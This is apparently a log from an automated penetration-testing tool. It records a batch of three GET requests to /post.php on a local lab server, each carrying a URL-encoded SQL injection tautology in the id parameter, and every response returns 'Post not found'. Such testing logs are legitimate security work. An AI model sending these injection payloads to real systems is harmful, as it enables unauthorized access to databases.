# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-10
- **Identifier**: sqli_encoded_and_post_contact
- **Call ID**: 3IflsNblMu1gR3SE4iKXIeTuKnY

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32798
concurrent: 6
delay-seconds: 0
https: "no"
max-body-size: 2048
method: GET
paths: |-
    /post.php
    /post.php
    /post.php
query-params: id=EternalBlue%27%20OR%201%3D1--
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 3
[info] Concurrency: 6, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [3/3] /post.php -> Status: 200, Size: 22 bytes
[info] [1/3] /post.php -> Status: 200, Size: 22 bytes
[info] [2/3] /post.php -> Status: 200, Size: 22 bytes
[info] === Batch Request Summary ===
[info] Total: 3, Success: 3, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3732378481.txt
[info] === Batch HTTP Request Results ===
Total Requests: 3
Successful: 3
Filtered: 0
Errors: 0

--- Request #3 ---
Path: /post.php
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:08:30 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #1 ---
Path: /post.php
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:08:30 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #2 ---
Path: /post.php
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:08:30 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 3      /post.php                                          200      22        
[info] 1      /post.php                                          200      22        
[info] 2      /post.php                                          200      22        
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
